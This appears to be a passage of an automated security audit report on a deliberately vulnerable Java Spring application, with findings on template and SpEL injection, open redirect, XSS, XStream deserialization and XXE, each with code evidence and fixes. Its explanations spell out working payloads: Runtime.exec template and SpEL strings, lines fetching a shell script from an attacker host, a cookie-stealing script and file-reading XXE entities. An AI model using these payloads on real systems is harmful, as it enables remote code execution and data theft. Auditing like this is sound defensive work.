- **Explanation**: The raw, attacker-controlled `template` query parameter is passed directly as the template source to `Velocity.evaluate()`. Velocity templates can invoke arbitrary Java methods via reflection, so any unauthenticated attacker can achieve remote code execution with a single GET request, e.g.:
`GET /ssti/velocity?template=%23set($e%3D%22e%22)%3B$e.getClass().forName(%22java.lang.Runtime%22).getMethod(%22getRuntime%22,null).invoke(null,null).exec(%22calc%22)`
which decodes to `#set($e="e");$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("calc")` and executes an OS command on the server. Impact is full server compromise: arbitrary command execution, file read/write, data exfiltration, and lateral movement. The endpoint has no authentication or input validation, and `Velocity.evaluate()` with user-supplied template content is unsafe regardless of Velocity version. The fix is to never pass user input as template source — use it only as a context variable (or remove the endpoint).

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] SpEL Expression Injection leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/SpEL.java:27`
- **CWE**: CWE-917
- **Evidence**:
```
@RequestMapping("/spel/vuln1")
public String spel_vuln1(String value) {
    ExpressionParser parser = new SpelExpressionParser();
    return parser.parseExpression(value).getValue().toString();
}
```
- **Explanation**: The attacker-controlled request parameter `value` is passed directly to `SpelExpressionParser.parseExpression()` and evaluated with the default (implicit) `StandardEvaluationContext`, which permits type references (`T(...)`), static method calls, and constructor invocation. An unauthenticated attacker can send `GET /spel/vuln1?value=T(java.lang.Runtime).getRuntime().exec("curl http://attacker/shell.sh")` (or `new java.lang.ProcessBuilder(...)`), achieving arbitrary command execution on the server. The evaluation result is echoed back in the response, giving the attacker direct output of the expression.

### [CRITICAL] SpEL Template Injection leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/SpEL.java:39`
- **CWE**: CWE-917
- **Evidence**:
```
StandardEvaluationContext context = new StandardEvaluationContext();
SpelExpressionParser parser = new SpelExpressionParser();
Expression expression = parser.parseExpression(value, new TemplateParserContext());
Object x = expression.getValue(context);    // trigger vulnerability point
```
- **Explanation**: User input is parsed as a SpEL template and evaluated against an explicit `StandardEvaluationContext`, which enables the full power of the SpEL language (type references, static methods, constructors). Although the payload must be wrapped in the template delimiters, an unauthenticated attacker simply sends `GET /spel/vuln2?value=#{T(java.lang.Runtime).getRuntime().exec('curl http://attacker/shell.sh')}` to execute arbitrary operating-system commands on the host. The evaluated result is returned in the HTTP response, allowing direct exfiltration of command output.

(Note: the `/spel/sec` endpoint at line 47 correctly uses `SimpleEvaluationContext.forReadOnlyDataBinding()`, which blocks type references, constructors, and bean/method invocation, and is not exploitable.)

## src/main/java/org/joychou/controller/URLRedirect.java

### [MEDIUM] Open Redirect via Spring `redirect:` prefix
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:33`
- **CWE**: CWE-601
- **Evidence**:
```java
@GetMapping("/redirect")
public String redirect(@RequestParam("url") String url) {
    return "redirect:" + url;
}
```
- **Explanation**: The user-supplied `url` parameter is concatenated directly to the Spring `redirect:` prefix with no validation or whitelist check. Spring treats any absolute URL after `redirect:` as an external redirect target, so a request such as `/urlRedirect/redirect?url=http://evil.com` (or `//evil.com`) returns a redirect to the attacker-controlled site. An attacker can abuse this in phishing campaigns, and to steal OAuth/SSO tokens or session values that are passed via redirect URLs, since the link points at the legitimate application domain.

### [MEDIUM] Open Redirect via user-controlled `Location` header
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:45`
- **CWE**: CWE-601
- **Evidence**:
```java
String url = request.getParameter("url");
response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
response.setHeader("Location", url);
```
- **Explanation**: The raw `url` request parameter is written into the HTTP `Location` header together with a 301 status. A request like `/urlRedirect/setHeader?url=http://evil.com` makes the server issue a permanent redirect to any attacker-chosen site. Because 301 responses are aggressively cached by browsers and proxies, the attacker-controlled redirect can persist even after the vulnerability is fixed. No validation is performed on the URL.

### [MEDIUM] Open Redirect via `sendRedirect`
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:56`
- **CWE**: CWE-601
- **Evidence**:
```java
String url = request.getParameter("url");
response.sendRedirect(url); // 302 redirect
```
- **Explanation**: `HttpServletResponse.sendRedirect()` is called with the unvalidated `url` request parameter, so any absolute URL (e.g. `/urlRedirect/sendRedirect?url=http://evil.com`) or protocol-relative URL (`//evil.com`) results in a 302 redirect to an attacker-controlled destination. This enables phishing links that originate from the trusted application domain and can be used to launder users through the attacker's site to capture credentials or tokens.

Note: the remaining endpoints are not vulnerable — `/urlRedirect/forward` only forwards within the application via `RequestDispatcher`, and `/urlRedirect/sendRedirect/sec` validates the URL against a whitelist (`SecurityUtil.checkURL`) before redirecting.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected XSS in `/xss/reflect`
- **File**: `src/main/java/org/joychou/controller/XSS.java:30`
- **CWE**: CWE-79
- **Evidence**:
```java
@RequestMapping("/reflect")
@ResponseBody
public static String reflect(String xss) {
    return xss;
}
```
- **Explanation**: The `xss` request parameter is returned verbatim in the response body with no output encoding. Because the handler returns a raw `String` via `@ResponseBody`, Spring's `StringHttpMessageConverter` honors the browser's `Accept: text/html` header and serves the response as `text/html`, so any markup is rendered. A victim who clicks a crafted link such as `http://host:8080/xss/reflect?xss=<script>alert(1)</script>` (or `<img src=x onerror=...>`) executes attacker-controlled JavaScript in the context of the application origin, enabling cookie/session theft, keylogging, and defacement.

### [HIGH] Stored XSS via attacker-controlled cookie rendered by `/xss/stored/show`
- **File**: `src/main/java/org/joychou/controller/XSS.java:58`
- **CWE**: CWE-79
- **Evidence**:
```java
@RequestMapping("/stored/store")
@ResponseBody
public String store(String xss, HttpServletResponse response) {
    Cookie cookie = new Cookie("xss", xss);
    response.addCookie(cookie);
    ...
@RequestMapping("/stored/show")
@ResponseBody
public String show(@CookieValue("xss") String xss) {
    return xss;
}
```
- **Explanation**: The injection point is `store` (line 43), which writes the raw `xss` request parameter into a cookie with no validation or encoding. The sink is `show` (line 58), which returns the cookie value unencoded in the response body (again rendered as HTML when the client sends `Accept: text/html`). An attacker can persist a payload (e.g., by luring the victim to `/xss/stored/store?xss=<script>document.location='//evil/?c='+document.cookie</script>`, or by setting the `xss` cookie via a related subdomain since the cookie lacks `HttpOnly`/`Secure`/domain hardening). Every subsequent visit of the victim to `/xss/stored/show` then executes the stored payload, giving persistent JavaScript execution in the trusted origin.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] Unsafe XStream deserialization leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:28-29`
- **CWE**: CWE-502
- **Evidence**:
```java
XStream xstream = new XStream(new DomDriver());
xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
xstream.fromXML(xml);
```
- **Explanation**: The `/xstream` endpoint takes attacker-controlled XML straight from the request body and deserializes it with XStream while `AnyTypePermission.ANY` disables XStream's entire type-security framework. This allows an unauthenticated attacker to instantiate arbitrary classes available on the application classpath simply by POSTing crafted XML (with `Content-Type: application/xml`). Well-known XStream gadget chains (e.g., dynamic proxies combined with `java.beans.EventHandler`, `ProcessBuilder`, `java.io.FileOutputStream`, or JNDI/`InitialContext` based payloads) can then be triggered to achieve arbitrary command execution, arbitrary file write, or SSRF. The code comment claims updating XStream to 1.4.11 fixes the issue, but line 28 explicitly grants any-type permission, which the comment itself acknowledges makes *all* XStream versions vulnerable again. Impact is full remote code execution on the server. The correct fix is to never use `AnyTypePermission.ANY` on untrusted input and instead whitelist only the concrete types that must be deserialized (e.g., `xstream.allowTypes(...)`) with an up-to-date XStream version.

## src/main/java/org/joychou/controller/XXE.java

### [HIGH] XXE via default XMLReader in `/xxe/xmlReader/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:53-54`
- **CWE**: CWE-611
- **Evidence**:
```java
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: The `XMLReader` is created with default features, leaving external general/parameter entities and DOCTYPE declarations enabled. A POST to `/xxe/xmlReader/vuln` with `<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>` makes the parser resolve the external entity, allowing arbitrary local file read, SSRF against internal services (e.g., cloud metadata endpoints), and denial of service via entity expansion (billion laughs).

### [HIGH] XXE via JDOM SAXBuilder in `/xxe/SAXBuilder/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:92-94`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXBuilder builder = new SAXBuilder();
// org.jdom2.Document document
builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: `SAXBuilder` is instantiated without disabling DTDs or external entities. An attacker POSTs XML containing an external entity definition to `/xxe/SAXBuilder/vuln`; the parser fetches the referenced URI, enabling local file disclosure (e.g., `file:///etc/passwd`, application config files with secrets), internal SSRF, and entity-expansion DoS.

### [HIGH] XXE via dom4j SAXReader in `/xxe/SAXReader/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:129-131`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXReader reader = new SAXReader();
// org.dom4j.Document document
reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: dom4j `SAXReader` with default configuration resolves external entities. A crafted POST body to `/xxe/SAXReader/vuln` with a DOCTYPE defining `<!ENTITY x SYSTEM "file:///...">` triggers arbitrary file read or internal network requests (SSRF) from the server.

### [HIGH] XXE via SAXParser in `/xxe/SAXParser/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:166-168`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: `SAXParserFactory.newInstance()` is used without setting `disallow-doctype-decl` or disabling external entities. An attacker POSTs XML with external entity declarations to `/xxe/SAXParser/vuln`, causing the server to read local files or make requests to internal-only hosts (SSRF), and enabling DoS via recursive entity expansion.

### [HIGH] XXE via Apache Commons Digester in `/xxe/Digester/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:204-205`
- **CWE**: CWE-611
- **Evidence**:
```java
Digester digester = new Digester();
digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: `Digester` wraps a default SAX parser with no hardening features applied. External entities in a POST body to `/xxe/Digester/vuln` are resolved by the underlying parser, allowing arbitrary file read, SSRF to internal services, and entity-explosion denial of service.

### [HIGH] XXE with in-band response in `/xxe/DocumentBuilder/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:239-255`
- **CWE**: CWE-611
- **Evidence**:
```java
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);  // parse xml
...
buf.append(String.format("%s: %s\n", node.getNodeName(), node.getTextContent()));
...
return buf.toString();
```
- **Explanation**: The DOM parser is created with default (unsafe) settings and the parsed node content is returned directly in the HTTP response. This is a non-blind XXE: an attacker sends `<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r><t>&x;</t></r>` to `/xxe/DocumentBuilder/vuln` and the resolved file contents are echoed back in the response body, giving direct arbitrary local file disclosure (credentials, config) plus internal SSRF.

### [HIGH] XInclude / XXE in `/xxe/DocumentBuilder/xinclude/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:292-298`
- **CWE**: CWE-611
- **Evidence**:
```java
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
DocumentBuilder db = dbf.newDocumentBuilder();
StringReader sr = new StringReader(body);
InputSource is = new InputSource(sr);
Document document = db.parse(is);  // parse xml
```
- **Explanation**: XInclude support is explicitly enabled while no features disable external entities or DOCTYPE. An attacker POSTs a document using `<xi:include href="file:///etc/passwd" parse="text"/>` (or classic external entities) to `/xxe/DocumentBuilder/xinclude/vuln`; the parser resolves the include, allowing local file read and SSRF against internal hosts.

### [HIGH] XXE via SAXParser-derived XMLReader in `/xxe/XMLReader/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:348-351`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser saxParser = spf.newSAXParser();
XMLReader xmlReader = saxParser.getXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: The `XMLReader` obtained from the SAX parser is used with default features — no `disallow-doctype-decl` or external-entity disabling. A POST to `/xxe/XMLReader/vuln` with an external-entity payload causes the server to resolve attacker-controlled URIs, resulting in local file disclosure, internal SSRF, and entity-expansion DoS.

### [HIGH] XXE via dom4j `DocumentHelper.parseText` in `/xxe/DocumentHelper/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:391-392`
- **CWE**: CWE-611
- **Evidence**:
```java
String body = WebUtils.getRequestBody(req);
DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: `DocumentHelper.parseText` uses a default SAXReader; dom4j versions prior to 2.1.1 (the code comment itself states the fix is upgrading to ≥ 2.1.1) resolve external entities. An attacker POSTs a DOCTYPE with an external entity to `/xxe/DocumentHelper/vuln`, causing arbitrary file read or internal SSRF depending on the deployed dom4j version.

### [HIGH] XXE via XMLBeam projection (CVE-2018-1259) in `/xxe/xmlbeam/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:419-437`
- **CWE**: CWE-611
- **Evidence**:
```java
@PostMapping(value = "/xmlbeam/vuln")
HttpEntity<String> post(@RequestBody UserPayload user) {
    try {
        logger.info(user.toString());
        return ResponseEntity.ok(String.format("hello, %s!", user.getUserName()));
    }catch (Exception e){
        e.printStackTrace();
        return ResponseEntity.ok("error");
    }
}

/**
 * The projection interface using XPath and JSON Path expression to selectively pick elements from the payload.
 */
@ProjectedPayload
public interface UserPayload {
    @XBRead("//userName")
    String getUserName();
}
```
- **Explanation**: This matches CVE-2018-1259: when a request with `Content-Type: application/xml` is bound to an `@ProjectedPayload` projection, XMLBeam's `ProjectingHttpMessageConverter` parses the body with an unhardened parser that resolves external entities. An attacker sends XML with an external entity (`<!ENTITY x SYSTEM "file:///etc/passwd">`) referenced by the `//userName` XPath; the resolved content is embedded in the response (`hello, %s!`), yielding direct in-band arbitrary file read and SSRF. Affected versions of spring-data-commons must be upgraded (the fixed behavior requires the patched XMLBeam configuration).

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [HIGH] XXE via user-supplied OOXML file parsed by XSSFWorkbook
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```java
@PostMapping("/readxlsx")
@ResponseBody
public String ooxml_xxe(MultipartFile file) throws IOException {
    XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The endpoint accepts an unauthenticated file upload and passes the attacker-controlled stream directly to `XSSFWorkbook`. An `.xlsx` file is a ZIP archive of XML parts (`[Content_Types].xml`, `.rels`, `sharedStrings.xml`, ...). In Apache POI versions below 3.15 (as documented in the class Javadoc for this deployment), POI parses these XML parts with a parser that does not disable external entity resolution. An attacker crafts a malicious `.xlsx` containing a DTD with external entities (e.g., `<!ENTITY xxe SYSTEM "file:///etc/passwd">` in `[Content_Types].xml` and referencing it via a parameter entity in a remote DTD for out-of-band exfiltration) and uploads it to `/ooxml/readxlsx`. POI resolves the entities during parsing, allowing arbitrary local file read on the server, SSRF against internal services, and, in POI ≤ 3.14, entity-expansion/zip-bomb denial of service. The fix noted in the file is upgrading poi-ooxml to ≥ 3.15, where external entities are prohibited by default.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XML External Entity (XXE) injection via malicious XLSX upload
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```java
@PostMapping("/readxlsx")
public void xllx_streamer_xxe(MultipartFile file) throws IOException {
    StreamingReader.builder().open(file.getInputStream());
}
```
- **Explanation**: The endpoint passes an attacker-controlled multipart upload directly to `xlsx-streamer`'s `StreamingReader.open()`. XLSX files are ZIP archives containing XML parts (e.g., `xl/workbook.xml`). Versions of xlsx-streamer below 2.1.0 (the code's own comment notes the fix is "update xlsx-streamer to 2.1.0 or above") parse these XML parts with an XML parser that does not disable DTDs or external entity resolution. An attacker crafts a spreadsheet whose embedded XML contains a malicious DOCTYPE, e.g. `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>` or an external parameter entity pointing at `http://internal-host/`. When the server opens the file, the parser resolves the entities, allowing the attacker to read arbitrary local files (returned via error messages or exfiltrated out-of-band through OOB channels like FTP/HTTP parameter entities), perform SSRF against internal services, and potentially cause denial of service via entity expansion ("billion laughs"). The endpoint is unauthenticated, so any remote user can exploit it by POSTing a crafted `.xlsx` to `/xlsx-streamer/readxlsx`.

## src/main/java/org/joychou/security/WebSecurityConfig.java



## src/main/resources/logback-online.xml

### [LOW] JMX Configurator exposes runtime logging control via JMX
- **File**: `src/main/resources/logback-online.xml:11`
- **CWE**: CWE-284 (Improper Access Control)
- **Evidence**:
```
<jmxConfigurator/>
```
- **Explanation**: The `<jmxConfigurator/>` element registers JMX MBeans that allow runtime modification of the logging configuration (changing log levels, reloading configuration, disabling loggers). If the JVM's JMX agent is exposed on a network interface without strong authentication — a common misconfiguration in production environments — an attacker can invoke these MBeans to disable logging entirely (e.g., set root level to `OFF`), erasing audit trails and covering their tracks during an intrusion. This element is also deprecated in recent logback versions. Removing it or ensuring JMX is bound only to localhost with authentication eliminates this attack surface.
